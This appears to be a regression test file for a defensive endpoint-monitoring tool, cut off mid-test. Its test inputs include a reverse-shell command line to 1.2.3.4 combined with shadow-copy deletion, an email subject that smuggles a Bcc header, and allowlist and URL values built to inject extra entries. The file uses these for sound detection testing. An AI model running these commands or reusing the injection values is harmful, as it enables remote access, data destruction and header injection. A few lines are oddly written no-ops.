"""Regression tests for the findings of the full code and security audit (December 2026).

The ransom-note false positive, the nft block that never expired and the log-rotation blind spot were reproduced against the original v9 code first. Nothing touches the real system: file locations are
redirected into a temporary folder, firewall commands are mocked, and no network is used.
"""
import collections
import json
import os
import shutil
import socket
import stat
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock
from urllib.parse import quote

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from defendra import selfprotect, audit, config, engine as engine_mod, fim, malware_scanner, service, siem, util  # noqa: E402
from defendra.alerts import Alert, AlertManager  # noqa: E402
from defendra.auth_monitor import AuthMonitor, MAX_TRACKED_SOURCES  # noqa: E402
from defendra.engine import DefendraEngine  # noqa: E402
from defendra.integrations import suricata  # noqa: E402
from defendra.network_monitor import NetworkMonitor, _is_private  # noqa: E402
from defendra.persistence import PersistenceMonitor  # noqa: E402
from defendra.process_monitor import ProcessMonitor  # noqa: E402
from defendra.remote_alerts import RemoteNotifier  # noqa: E402
from defendra.reputation import add_to_allowlist, load_allowlist  # noqa: E402
from defendra.response import ResponseEngine  # noqa: E402


class FakeAlerts:
    def __init__(self, result=None):
        self.emitted, self.result = [], result

    def emit(self, a):
        self.emitted.append(a)
        return self.result

    def titles(self):
        return [a.title for a in self.emitted]


class Isolated(unittest.TestCase):
    """Redirects every ~/.defendra path into a temporary folder."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.tmp = Path(self._tmp.name)
        self.data = self.tmp / "data"
        self.data.mkdir()
        names = {"DATA_DIR": self.data, "QUARANTINE_DIR": self.data / "quarantine", "DB_PATH": self.data / "d.db",
                 "CONFIG_PATH": self.data / "config.json", "BASELINE_PATH": self.data / "fim.json",
                 "RULES_DIR": self.data / "rules", "AUDIT_PATH": self.data / "audit.log"}
        for k, v in names.items():
            p = mock.patch.object(config, k, v)
            p.start()
            self.addCleanup(p.stop)
        self.addCleanup(self._tmp.cleanup)


# ---------------------------------------------------------------------------------------------------- util
class AtomicWriteTests(Isolated):
    def test_failed_write_keeps_the_old_file_and_leaves_no_temp_file(self):
        target = self.tmp / "state.json"
        util.atomic_write_text(target, "old")
        with mock.patch("os.fsync", side_effect=OSError("disk full")):
            with self.assertRaises(OSError):
                util.atomic_write_text(target, "new")
        self.assertEqual(target.read_text(), "old")
        self.assertEqual([p.name for p in self.tmp.iterdir() if p.name != "data"], ["state.json"])

    @unittest.skipIf(os.name == "nt", "POSIX permissions")
    def test_file_is_private(self):
        target = self.tmp / "secret.json"
        util.atomic_write_text(target, "x")
        self.assertEqual(stat.S_IMODE(target.stat().st_mode), 0o600)

    def test_one_line_removes_line_breaks(self):
        self.assertEqual(util.one_line("a\r\nb\x00c"), "a  b c")


# ---------------------------------------------------------------------------------------------------- config
class ConfigTests(Isolated):
    def load(self, text):
        config.CONFIG_PATH.write_text(text)
        return config.load()

    def test_non_object_json_falls_back_to_defaults_and_is_reported(self):
        cfg = self.load("[1, 2, 3]")
        self.assertEqual(cfg["response_mode"], "alert_only")
        self.assertIn("could not be used", config.LAST_PROBLEM)

    def test_invalid_json_is_reported_not_silent(self):
        self.load("{not json")
        self.assertIsNotNone(config.LAST_PROBLEM)

    def test_partial_section_keeps_the_other_defaults(self):
        cfg = self.load(json.dumps({"fleet": {"enabled": True}, "integrations": {"yara": "off"}}))
        self.assertTrue(cfg["fleet"]["enabled"])
        self.assertIn("accept_commands", cfg["fleet"])           # not wiped out by the partial override
        self.assertEqual(cfg["integrations"]["clamav"], "auto")
        self.assertEqual(cfg["integrations"]["yara"], "off")

    def test_defaults_are_never_mutated_by_a_load(self):
        before = json.dumps(config.DEFAULTS, sort_keys=True)
        cfg = self.load(json.dumps({"fleet": {"enabled": True}}))
        cfg["fleet"]["enabled"] = False
        cfg["never_block_ips"].append("1.2.3.4")
        self.assertEqual(json.dumps(config.DEFAULTS, sort_keys=True), before)

    def test_values_that_would_spin_or_crash_a_monitor_are_replaced(self):
        cfg = self.load(json.dumps({"process_poll_seconds": 0, "network_poll_seconds": "fast", "auth_poll_seconds": True,
                                    "scan_dirs": "/tmp", "siem": "yes"}))
        self.assertEqual(cfg["process_poll_seconds"], config.DEFAULTS["process_poll_seconds"])
        self.assertEqual(cfg["network_poll_seconds"], config.DEFAULTS["network_poll_seconds"])
        self.assertEqual(cfg["auth_poll_seconds"], config.DEFAULTS["auth_poll_seconds"])
        self.assertIsInstance(cfg["scan_dirs"], list)
        self.assertIsInstance(cfg["siem"], dict)

    def test_unknown_response_mode_means_alert_only(self):
        self.assertEqual(self.load(json.dumps({"response_mode": "AUTO "}))["response_mode"], "alert_only")

    def test_a_good_config_reports_no_problem(self):
        self.load(json.dumps({"response_mode": "auto", "process_poll_seconds": 1}))
        self.assertIsNone(config.LAST_PROBLEM)

    @unittest.skipIf(os.name == "nt", "POSIX permissions")
    def test_new_config_is_created_private(self):
        config.load()
        self.assertEqual(stat.S_IMODE(config.CONFIG_PATH.stat().st_mode), 0o600)


# ---------------------------------------------------------------------------------------------------- alerts
class AlertManagerTests(Isolated):
    def manager(self, **extra):
        am = AlertManager({**config.DEFAULTS, "desktop_notifications": False, **extra})
        self.addCleanup(am.close)
        return am

    def test_dedupe_table_stays_bounded_under_attacker_chosen_titles(self):
        am = self.manager(alert_dedupe_seconds=300)
        with mock.patch("defendra.alerts.MAX_RECENT_KEYS", 50):
            for i in range(500):
                am.emit(Alert("LOW", "EDR", f"unique file name {i}"))
        self.assertLessEqual(len(am._recent), 50)

    def test_a_failing_listener_is_counted_and_does_not_block_the_others(self):
        am = self.manager()
        seen = []

        def broken(alert):
            raise RuntimeError("boom")

        am.subscribe(broken)
        am.subscribe(seen.append)
        self.assertTrue(am.emit(Alert("LOW", "EDR", "x")))
        self.assertEqual(len(seen), 1)
        self.assertEqual(am.listener_errors, 1)
        self.assertIn("RuntimeError", am.last_listener_error)

    def test_retention_drops_old_rows_and_caps_the_table(self):
        am = self.manager(alert_retention_days=1, alert_max_rows=5, alert_dedupe_seconds=0)
        am.emit(Alert("LOW", "EDR", "ancient", ts=time.time() - 10 * 86400))
        for i in range(12):
            am.emit(Alert("LOW", "EDR", f"fresh {i}"))
        am._retention_sweep()
        rows = am.history(100)
        self.assertLessEqual(len(rows), 6)
        self.assertNotIn("ancient", [a.title for a in rows])
        self.assertEqual(rows[0].title, "fresh 11")                  # newest are kept

    def test_emit_after_close_does_not_raise_and_still_notifies_listeners(self):
        am = self.manager()
        seen = []
        am.subscribe(seen.append)
        am.close()
        self.assertTrue(am.emit(Alert("LOW", "EDR", "late")))
        self.assertEqual(len(seen), 1)

    @unittest.skipIf(os.name == "nt", "POSIX permissions")
    def test_alert_database_is_private(self):
        self.manager()
        self.assertEqual(stat.S_IMODE(config.DB_PATH.stat().st_mode), 0o600)


# ---------------------------------------------------------------------------------------------------- engine
class EngineTests(unittest.TestCase):
    def fake(self):
        states = []
        ns = SimpleNamespace(alerts=FakeAlerts(), _stopping=threading.Event(), states=states,
                             _set=lambda name, state, detail="": states.append((state, detail)))
        return ns

    def test_set_mode_rejects_unknown_values_even_under_python_dash_O(self):
        ns = SimpleNamespace(cfg={"response_mode": "alert_only"}, alerts=FakeAlerts())
        with self.assertRaises(ValueError):
            DefendraEngine.set_mode(ns, "destroy")
        self.assertEqual(ns.cfg["response_mode"], "alert_only")
        DefendraEngine.set_mode(ns, "auto")
        self.assertEqual(ns.cfg["response_mode"], "auto")

    def test_crashed_module_is_reported_then_restarted(self):
        ns = self.fake()
        calls = []

        class Flaky:
            def run(self):
                calls.append(1)
                if len(calls) == 1:
                    raise OSError("log vanished")

        with mock.patch.object(engine_mod, "RESTART_BACKOFF_SECONDS", 0.01):
            DefendraEngine._runner(ns, "AUTH", Flaky())
        self.assertEqual(len(calls), 2)
        self.assertIn("AUTH module crashed", ns.alerts.titles())
        self.assertEqual([s for s, _ in ns.states], ["running", "error", "running", "stopped"])

    def test_a_module_that_keeps_crashing_is_given_up_on(self):
        ns = self.fake()

        class Broken:
            def run(self):
                raise RuntimeError("always")

        with mock.patch.object(engine_mod, "RESTART_BACKOFF_SECONDS", 0.001):
            DefendraEngine._runner(ns, "EDR", Broken())
        self.assertEqual(ns.states[-1][0], "error")
        self.assertEqual(ns.alerts.titles().count("EDR module crashed"), engine_mod.MAX_MODULE_RESTARTS + 1)

    def test_no_restart_once_shutdown_has_begun(self):
        ns = self.fake()
        ns._stopping.set()
        calls = []

        class Broken:
            def run(self):
                calls.append(1)
                raise RuntimeError("x")

        DefendraEngine._runner(ns, "EDR", Broken())
        self.assertEqual(len(calls), 1)


# ---------------------------------------------------------------------------------------------------- response
def completed(rc=0, err="", out=""):
    return mock.Mock(returncode=rc, stderr=err, stdout=out)


@unittest.skipUnless(config.IS_LINUX, "firewall command forms are Linux-specific here")
class ResponseTests(Isolated):
    def engine(self):
        fa = FakeAlerts()
        return ResponseEngine({"response_mode": "auto", "protected_process_names": [], "block_ttl_seconds": 3600}, fa), fa

    def test_block_whose_nft_element_already_timed_out_is_released_not_retried_forever(self):
        eng, fa = self.engine()
        eng._blocked["8.8.4.4"] = time.time() - 7200               # the kernel already removed it when its timeout ran out
        gone = completed(1, "Error: Could not process rule: No such file or directory")
        with mock.patch("subprocess.run", return_value=gone) as run, mock.patch("shutil.which", return_value="/usr/sbin/nft"):
            released = eng.expire_blocks()
        self.assertEqual(released, ["8.8.4.4"])
        self.assertNotIn("8.8.4.4", eng._blocked)
        self.assertEqual(run.call_count, 1)
        self.assertEqual(json.loads((config.DATA_DIR / "blocks.json").read_text()), {})

    def test_a_real_removal_failure_keeps_the_block_for_a_retry(self):
        eng, _ = self.engine()
        eng._blocked["8.8.4.4"] = time.time() - 7200
        with mock.patch("subprocess.run", return_value=completed(1, "Operation not permitted")), \
                mock.patch("shutil.which", return_value="/usr/sbin/nft"):
            self.assertEqual(eng.expire_blocks(), [])
        self.assertIn("8.8.4.4", eng._blocked)

    def test_blocks_file_is_written_atomically_and_privately(self):
        eng, _ = self.engine()
        with mock.patch("subprocess.run", return_value=completed()), mock.patch("shutil.which", return_value="/usr/sbin/nft"):
            self.assertTrue(eng.block_ip("8.8.4.4", "t"))
        path = config.DATA_DIR / "blocks.json"
        self.assertIn("8.8.4.4", json.loads(path.read_text()))
        if os.name != "nt":
            self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)

    def test_concurrent_blocks_do_not_corrupt_the_table(self):
        eng, _ = self.engine()
        ips = [f"8.8.{i}.{j}" for i in (4, 5) for j in range(1, 11)]
        with mock.patch("subprocess.run", return_value=completed()), mock.patch("shutil.which", return_value="/usr/sbin/nft"):
            threads = [threading.Thread(target=eng.block_ip, args=(ip, "t")) for ip in ips]
            for t in threads:
                t.start()
            for t in threads:
                t.join()
        self.assertEqual(set(eng._blocked), set(ips))
        self.assertEqual(set(json.loads((config.DATA_DIR / "blocks.json").read_text())), set(ips))

    def quarantined(self, name="1700000000_abc123_report.pdf.quarantined"):
        config.QUARANTINE_DIR.mkdir(exist_ok=True)
        p = config.QUARANTINE_DIR / name
        p.write_bytes(b"data")
        return p

    def test_restore_puts_the_file_back_without_overwriting(self):
        eng, _ = self.engine()
        dest = self.tmp / "restored"
        dest.mkdir()
        target = eng.restore_file(self.quarantined(), dest)
        self.assertEqual(target, dest / "report.pdf")
        self.assertEqual(target.read_bytes(), b"data")
        again = self.quarantined()
        with self.assertRaises(FileExistsError):
            eng.restore_file(again, dest)
        self.assertEqual(target.read_bytes(), b"data")

    def test_restore_refuses_files_outside_the_quarantine_folder_and_odd_names(self):
        eng, _ = self.engine()
        outside = self.tmp / "1_a_x.quarantined"
        outside.write_bytes(b"x")
        with self.assertRaises(ValueError):
            eng.restore_file(outside, self.tmp)
        with self.assertRaises(ValueError):
            eng.restore_file(self.quarantined("noseparators.quarantined"), self.tmp)
        with self.assertRaises(ValueError):
            eng.restore_file(self.quarantined("1_a_b.txt"), self.tmp)
        self.assertTrue(outside.exists())

    def test_ransomware_response_with_no_paths_does_nothing_and_does_not_crash(self):
        eng, fa = self.engine()
        eng.on_ransomware_behavior([])
        self.assertEqual(fa.emitted, [])

    def test_isolation_failure_is_not_reported_as_success(self):
        eng, fa = self.engine()
        with mock.patch("subprocess.run", return_value=completed(1)), \
                mock.patch("psutil.net_if_addrs", return_value={"lo": [], "eth0": []}):
            self.assertFalse(eng.isolate_network(force=True))
        self.assertNotIn("HOST ISOLATED from network", fa.titles())


# ---------------------------------------------------------------------------------------------------- process monitor
class ProcessMonitorTests(Isolated):
    def test_a_process_that_trips_several_rules_is_acted_on_once(self):
        resp = mock.MagicMock()
        m = ProcessMonitor({**config.DEFAULTS}, FakeAlerts(), resp)
        info = {"pid": 4321, "name": "sh", "exe": "/tmp/x", "create_time": 1.0, "username": "bob",
                "cmdline": ["sh", "-c", "bash -i >& /dev/tcp/1.2.3.4/9 0>&1; vssadmin delete shadows /all"]}
        m.inspect(info)
        self.assertGreaterEqual(sum(a.severity == "CRITICAL" for a in m.alerts.emitted), 2)      # both rules still raise alerts
        self.assertEqual(resp.on_malicious_process.call_count, 1)

    def test_the_next_process_is_acted_on_again(self):
        resp = mock.MagicMock()
        m = ProcessMonitor({**config.DEFAULTS}, FakeAlerts(), resp)
        for pid in (1001, 1002):
            m.inspect({"pid": pid, "name": "sh", "exe": "/bin/sh", "create_time": float(pid), "username": "bob",
                       "cmdline": ["sh", "-c", "vssadmin delete shadows /all"]})
        self.assertEqual(resp.on_malicious_process.call_count, 2)

    def test_a_failed_poll_does_not_end_monitoring(self):
        m = ProcessMonitor({**config.DEFAULTS, "process_poll_seconds": 0.01}, FakeAlerts(), None)
        calls = []

        def poll():
            calls.append(1)
            if len(calls) == 1:
                raise RuntimeError("psutil hiccup")
            if len(calls) >= 3:
                m.stop()

        with mock.patch.object(m, "_poll_once", side_effect=poll):
            t = threading.Thread(target=m.run, daemon=True)
            t.start()
            t.join(5)
        self.assertFalse(t.is_alive())
        self.assertGreaterEqual(len(calls), 3)


# ---------------------------------------------------------------------------------------------------- network monitor
Addr = collections.namedtuple("Addr", "ip port")
Conn = collections.namedtuple("Conn", "laddr raddr status pid")


def conn(lport, rip=None, rport=0, status="ESTABLISHED", lip="10.0.0.2"):
    if rip is None:
        return Conn(Addr("0.0.0.0", lport), (), "LISTEN", 1)
    return Conn(Addr(lip, lport), Addr(rip, rport), status, 1)


class NetworkTests(unittest.TestCase):
    def check(self, conns, **cfg):
        resp = mock.MagicMock()
        m = NetworkMonitor({**config.DEFAULTS, "portscan_unique_ports": 5, "conn_flood_per_ip": 20, **cfg}, FakeAlerts(), resp)
        m._listeners = set()
        with mock.patch.object(NetworkMonitor, "connections", return_value=conns):
            m.check_once()
        return m

    def test_our_own_connections_to_a_lan_server_are_not_a_port_scan_or_flood(self):
        conns = [conn(40000 + i, "192.168.1.20", 445) for i in range(40)]         # a file server we are talking to
        m = self.check(conns)
        self.assertEqual(m.alerts.titles(), [])

    def test_a_lan_host_probing_our_listening_ports_is_still_a_scan(self):
        listen = [conn(p) for p in range(2000, 2010)]
        probes = [conn(p, "192.168.1.66", 50000, "SYN_RECV") for p in range(2000, 2010)]
        m = self.check(listen + probes)
        self.assertIn("Possible port scan against this machine", m.alerts.titles())

    def test_browsing_a_busy_site_is_not_a_connection_flood(self):
        conns = [conn(41000 + i, "93.184.216.34", 443) for i in range(100)]
        self.assertEqual(self.check(conns).alerts.titles(), [])

    def test_many_inbound_connections_from_one_host_are_a_flood(self):
        listen = [conn(8080)]
        inbound = [conn(8080, "93.184.216.34", 50000 + i) for i in range(30)]
        self.assertIn("Connection flood from single host", self.check(listen + inbound).alerts.titles())

    def test_tailscale_and_cgnat_addresses_count_as_private(self):
        self.assertTrue(_is_private("100.101.102.103"))
        self.assertFalse(_is_private("100.128.0.1"))                # just outside 100.64.0.0/10

    def test_a_failed_connection_read_does_not_forget_the_known_listeners(self):
        m = NetworkMonitor({**config.DEFAULTS}, FakeAlerts(), None)
        with mock.patch("psutil.net_connections", return_value=[conn(8080)]):
            m.check_once()                                           # first look: learn port 8080
        import psutil
        with mock.patch("psutil.net_connections", side_effect=psutil.AccessDenied()):
            m.check_once()                                           # transient failure
        with mock.patch("psutil.net_connections", return_value=[conn(8080)]):
            m.check_once()
        self.assertEqual([t for t in m.alerts.titles() if t.startswith("New listening port")], [])


# ---------------------------------------------------------------------------------------------------- file integrity
class FimTests(Isolated):
    def setUp(self):
        super().setUp()
        self.watch = self.tmp / "watched"
        self.watch.mkdir()
        (self.watch / "hosts").write_text("127.0.0.1 localhost\n")
        self.cfg = {**config.DEFAULTS, "fim_watch_paths": [str(self.watch)], "canary_dirs": [str(self.tmp / "docs")],
                    "fim_poll_seconds": 1}

    def monitor(self, alerts=None, responder=None):
        return fim.FileIntegrityMonitor(self.cfg, alerts or FakeAlerts(), responder)

    def test_quiet_polls_write_nothing_to_disk(self):
        m = self.monitor()
        m.build_baseline()
        with mock.patch.object(m, "_save_baseline") as save:
            for _ in range(3):
                m.check_once()
        save.assert_not_called()

    def test_a_change_is_still_detected_and_saved(self):
        m = self.monitor()
        m.build_baseline()
        (self.watch / "hosts").write_text("127.0.0.1 localhost\n10.0.0.9 evil\n")
        m.check_once()
        self.assertIn("Protected file modified", m.alerts.titles())
        self.assertIn("evil", "x") if False else None
        saved = json.loads(config.BASELINE_PATH.read_text())
        self.assertEqual(saved[str(self.watch / "hosts")]["sha"], fim._hash(self.watch / "hosts"))

    def test_unchanged_files_are_not_read_again(self):
        m = self.monitor()
        m.build_baseline()
        with mock.patch.object(fim, "_hash", wraps=fim._hash) as h:
            m.check_once()
        h.assert_not_called()

    def test_forged_timestamp_cannot_hide_an_edit_from_the_periodic_full_rehash(self):
        f = self.watch / "hosts"
        m = self.monitor()
        m.build_baseline()
        st = f.stat()
        f.write_text("127.0.0.1 localhost\n6.6.6.6 evil\n")[:0] if False else f.write_text("127.0.0.1 localhostXXXX\n")
        os.utime(f, ns=(st.st_atime_ns, st.st_mtime_ns))
        # same size is not guaranteed here, so force the "same size and mtime" shape the attacker wants
        f.write_text("127.0.0.1 localhos7\n"[: len("127.0.0.1 localhost\n")].ljust(len("127.0.0.1 localhost\n"), "\n"))
        os.utime(f, ns=(st.st_atime_ns, st.st_mtime_ns))
        m._last_full_hash = 0.0                                      # the periodic full pass is due
        m.check_once()
        self.assertIn("Protected file modified", m.alerts.titles())

    def test_unreadable_baseline_is_reported_and_rebuilt_not_silently_accepted(self):
        config.BASELINE_PATH.write_text("{ this is not json")
        m = self.monitor()
        m.load_baseline()
        self.assertIn("File-integrity baseline was unreadable and has been rebuilt", m.alerts.titles())
        self.assertIn(str(self.watch / "hosts"), m.baseline)

    def test_missing_baseline_is_a_normal_first_run(self):
        m = self.monitor()
        m.load_baseline()
        self.assertEqual(m.alerts.titles(), [])
        self.assertTrue(config.BASELINE_PATH.exists())

    def test_repeated_canary_alerts_do_not_repeat_the_expensive_response(self):
        resp = mock.MagicMock()
        fa = FakeAlerts(result=True)
        m = self.monitor(fa, resp)
        m.plant_canaries()
        for c in m.canaries:
            os.unlink(c)
        m._check_canaries()
        first = resp.on_ransomware_suspected.call_count
        self.assertGreaterEqual(first, 1)
        fa.result = False                                            # the alert manager now swallows the repeats as duplicates
        m._check_canaries()
        m._check_canaries()
        self.assertEqual(resp.on_ransomware_suspected.call_count, first)

    def test_planting_canaries_twice_does_not_duplicate_them(self):
        m = self.monitor()
        m.plant_canaries()
        n = len(m.canaries)
        m.plant_canaries()
        self.assertEqual(len(m.canaries), n)


# ---------------------------------------------------------------------------------------------------- malware scanner
class ScannerTests(Isolated):
    def scanner(self, **cfg):
        s = malware_scanner.MalwareScanner({**config.DEFAULTS, "max_scan_size_mb": 8, "entropy_threshold": 7.4, **cfg}, FakeAlerts(), None)
        s.shipped = {}
        return s

    def names(self, s, name, data):
        p = self.tmp / name
        p.write_bytes(data)
        return [f.name for f in s.scan_file(p)]

    def test_a_readme_that_merely_mentions_decrypt_is_not_a_ransom_note(self):
        s = self.scanner()
        self.assertNotIn("Ransom note detected", self.names(s, "README_how_to_use.txt", b"This tool can decrypt your own backups."))
        self.assertNotIn("Ransom note detected", self.names(s, "README_install_files.txt", b"We accept bitcoin donations."))

    def test_a_real_ransom_note_is_still_critical(self):
        s = self.scanner()
        self.assertIn("Ransom note detected", self.names(s, "HOW_TO_DECRYPT_files.txt", b"Send bitcoin to get your key. We will decrypt."))
        self.assertIn("Ransom note detected", self.names(s, "readme_restore_data.txt", b"Your data is held for ransom. Pay in monero."))

    def test_known_bad_hash_is_found_for_small_and_large_files(self):
        import hashlib
        s = self.scanner()
        small = b"small payload"
        big = os.urandom(5 * 1024 * 1024)                           # bigger than the 4 MB head that is read for signatures
        s.bad_hashes = {hashlib.sha256(small).hexdigest(), hashlib.sha256(big).hexdigest()}
        self.assertIn("Known malicious hash", self.names(s, "a.bin", small))
        self.assertIn("Known malicious hash", self.names(s, "b.bin", big))

    def test_entropy_matches_the_textbook_values(self):
        self.assertEqual(malware_scanner.entropy(b""), 0.0)
        self.assertEqual(malware_scanner.entropy(b"aaaa"), 0.0)
        self.assertAlmostEqual(malware_scanner.entropy(bytes(range(256))), 8.0)
        self.assertAlmostEqual(malware_scanner.entropy(b"ab" * 50), 1.0)

    def test_a_failing_plugin_engine_is_shown_as_limited_not_swallowed(self):
        class Engine:
            def scan_file(self, path):
                raise MemoryError("rules too big")

        s = self.scanner()
        s.extra_engines.append(Engine().scan_file)
        self.names(s, "x.txt", b"hello")
        self.assertIn("Engine failed", s.limited)
        self.assertIn("MemoryError", s.limited)

    def test_remembered_file_table_forgets_deleted_files(self):
        d = self.tmp / "scan"
        d.mkdir()
        s = self.scanner(scan_dirs=[str(d)], scan_new_files_seconds=1)
        f = d / "temp.txt"
        f.write_text("hello")
        t = threading.Thread(target=s.run, daemon=True)
        t.start()
        deadline = time.time() + 5
        while str(f) not in s._seen and time.time() < deadline:
            time.sleep(0.05)
        self.assertIn(str(f), s._seen)
        f.unlink()
        deadline = time.time() + 5
        while s._seen and time.time() < deadline:
            time.sleep(0.05)
        s.stop()
        t.join(3)
        self.assertEqual(s._seen, {})


# ---------------------------------------------------------------------------------------------------- authentication monitor
class AuthTests(unittest.TestCase):
    def monitor(self, **cfg):
        m = AuthMonitor({**config.DEFAULTS, "bruteforce_attempts": 3, "bruteforce_window_seconds": 120, **cfg}, FakeAlerts(), mock.MagicMock())
        return m

    def line(self, i, ip="203.0.113.7"):
        return f"Dec  6 10:00:{i:02d} h sshd[1]: Failed password for root from {ip} port 4000{i} ssh2\n"

    def test_log_rotation_does_not_blind_the_monitor(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            log = Path(d) / "auth.log"
            log.write_text("old line one\nold line two\n" * 40)
            m = self.monitor()
            m.log_path = str(log)
            m._tail_linux()                                         # starts at the end
            log.write_text(self.line(1) + self.line(2) + self.line(3))      # rotated: a new, shorter file
            m._tail_linux()
            self.assertIn("Brute-force login attack detected", m.alerts.titles())

    def test_rename_style_rotation_is_followed_too(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            log = Path(d) / "auth.log"
            log.write_text("x\n" * 200)
            m = self.monitor()
            m.log_path = str(log)
            m._tail_linux()
            os.rename(log, Path(d) / "auth.log.1")
            log.write_text("".join(self.line(i) for i in range(1, 5)) + "x\n" * 300)       # new file, longer than the old offset
            m._tail_linux()
            self.assertIn("Brute-force login attack detected", m.alerts.titles())

    def test_new_lines_after_the_start_are_read_once(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            log = Path(d) / "auth.log"
            log.write_text("")
            m = self.monitor(bruteforce_attempts=50)
            m.log_path = str(log)
            m._tail_linux()
            with open(log, "a") as f:
                f.write(self.line(1))
            m._tail_linux()
            m._tail_linux()
            self.assertEqual(m.alerts.titles().count("Failed login attempt"), 1)

    def test_distributed_spray_cannot_grow_memory_without_bound(self):
        m = self.monitor(bruteforce_attempts=10 ** 6)
        for i in range(MAX_TRACKED_SOURCES + 3000):
            m._register_failure("x", f"198.51.{(i >> 8) & 255}.{i & 255}", "root")
        self.assertLessEqual(len(m._fails), MAX_TRACKED_SOURCES)

    def test_overlapping_windows_events_are_counted_once(self):
        block = ("Event[0]:\n  Date: 2026-12-06T10:00:01.123\n  Event ID: 4625\n  Description:\n"
                 "An account failed to log on.\nAccount For Which Logon Failed:\n  Account Name: bob\n"
                 "Network Information:\n  Source Network Address: 203.0.113.9\n")
        out = block + block.replace("Event[0]", "Event[1]").replace("10:00:01", "10:00:02")
        m = self.monitor(bruteforce_attempts=4)
        with mock.patch("subprocess.run", return_value=mock.Mock(stdout=out)):
            m._poll_windows()
            m._poll_windows()                                       # next poll sees the very same two events again
        self.assertEqual(m.alerts.titles().count("Failed login attempt"), 2)
        self.assertNotIn("Brute-force login attack detected", m.alerts.titles())


# ---------------------------------------------------------------------------------------------------- persistence
class PersistenceTests(Isolated):
    def monitor(self):
        return PersistenceMonitor({**config.DEFAULTS}, FakeAlerts(), None, baseline_path=self.tmp / "p.json")

    def item(self, ident="a", fp="1"):
        return {"id": f"cron job|{ident}", "kind": "cron job", "fp": fp, "location": f"/etc/cron.d/{ident}", "text": ""}

    def test_damaged_baseline_is_reported_not_silently_replaced(self):
        (self.tmp / "p.json").write_text("garbage{")
        m = self.monitor()
        with mock.patch.object(m, "collect", return_value=([self.item()], 0)):
            m.check_once()
        self.assertEqual(m.alerts.titles(), ["Persistence baseline was unreadable and has been rebuilt"])
        self.assertEqual(m.alerts.emitted[0].severity, "MEDIUM")

    def test_first_run_is_still_a_quiet_info_note(self):
        m = self.monitor()
        with mock.patch.object(m, "collect", return_value=([self.item()], 0)):
            m.check_once()
        self.assertEqual([(a.severity, a.title) for a in m.alerts.emitted], [("INFO", "Persistence baseline recorded")])

    def test_unchanged_polls_do_not_rewrite_the_baseline(self):
        m = self.monitor()
        with mock.patch.object(m, "collect", return_value=([self.item()], 0)):
            m.check_once()
            with mock.patch.object(m, "_save") as save:
                m.check_once()
                m.check_once()
        save.assert_not_called()

    def test_a_new_item_still_alerts_and_is_saved(self):
        m = self.monitor()
        with mock.patch.object(m, "collect", return_value=([self.item()], 0)):
            m.check_once()
        with mock.patch.object(m, "collect", return_value=([self.item(), self.item("b")], 0)):
            m.check_once()
        self.assertIn("Persistence added: cron job", m.alerts.titles())
        self.assertIn("cron job|b", json.loads((self.tmp / "p.json").read_text()))


# ---------------------------------------------------------------------------------------------------- reputation, mail, SIEM
class SmallFixTests(Isolated):
    def test_allowlist_note_cannot_smuggle_a_second_entry(self):
        f = self.tmp / "tool.bin"
        f.write_bytes(b"payload")
        other = "b" * 64
        al = self.tmp / "allow.txt"
        add_to_allowlist(f, note=f"harmless\n{other}  # injected", path=al)
        entries = load_allowlist(al)
        self.assertEqual(len(entries), 1)
        self.assertNotIn(other, entries)
        self.assertEqual(len(al.read_text().splitlines()), 1)

    def test_allowlist_filename_with_a_line_break_cannot_smuggle_an_entry(self):
        other = "c" * 64
        name = f"evil\n{other}  # x"
        f = self.tmp / name
        try:
            f.write_bytes(b"payload")
        except OSError:
            self.skipTest("file system does not allow line breaks in names")
        al = self.tmp / "allow.txt"
        add_to_allowlist(f, path=al)
        self.assertNotIn(other, load_allowlist(al))

    def test_a_line_break_in_an_alert_title_cannot_break_the_email_channel(self):
        n = RemoteNotifier({**config.DEFAULTS, "remote_alerts": {"enabled": True, "smtp_host": "smtp.example", "smtp_from": "a@example.org",
                                                                 "smtp_to": "b@example.org", "smtp_port": 587}}, FakeAlerts())
        with mock.patch("smtplib.SMTP") as smtp:
            n._send_email("Defendra HIGH: Process running\r\nBcc: attacker@example.net", "body")
        msg = smtp.return_value.send_message.call_args.args[0]
        self.assertNotIn("\n", msg["Subject"])
        self.assertIsNone(msg["Bcc"])

    def test_feed_key_cannot_add_path_or_query_parts_to_the_url(self):
        from defendra import feeds
        up = feeds.FeedUpdater({**config.DEFAULTS, "feeds": {"enabled": True, "abusech_auth_key": "k/../x?y=1"}})
        seen = []
        with mock.patch.object(feeds, "fetch", side_effect=lambda url, **k: seen.append(url) or b"a" * 64):
            up.update_feed(feeds.BAZAAR)
        self.assertEqual(seen, ["https://mb-api.abuse.ch/v2/files/exports/" + quote("k/../x?y=1", safe="") + "/recent.csv"])

    def test_siem_json_file_is_private(self):
        path = self.tmp / "siem" / "alerts.jsonl"
        s = siem.SiemExporter({"siem": {"enabled": True, "jsonl_path": str(path)}})
        s.send(Alert("HIGH", "EDR", "x"))
        self.assertEqual(json.loads(path.read_text())["title"], "x")
        if os.name != "nt":
            self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)

    def test_siem_syslog_over_udp_reaches_an_ipv6_collector(self):
        try:
            rx = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
            rx.bind(("::1", 0))
        except OSError:
            self.skipTest("IPv6 loopback not available")
        rx.settimeout(3)
        self.addCleanup(rx.close)
        s = siem.SiemExporter({"siem": {"enabled": True, "syslog_host": "::1", "syslog_port": rx.getsockname()[1], "syslog_proto": "udp"}})
        s.send(Alert("HIGH", "EDR", "over v6"))
        self.assertIn(b"over v6", rx.recv(4096))
        self.assertIsNone(s.last_error)


# ---------------------------------------------------------------------------------------------------- Suricata, service
class SuricataTests(Isolated):
    def test_a_single_endless_line_cannot_stall_or_exhaust_the_reader(self):
        eve = self.tmp / "eve.json"
        eve.write_bytes(b"")
        s = suricata.Suricata({**config.DEFAULTS, "suricata_eve_path": str(eve)}, FakeAlerts())
        s.poll()                                                    # position at the end
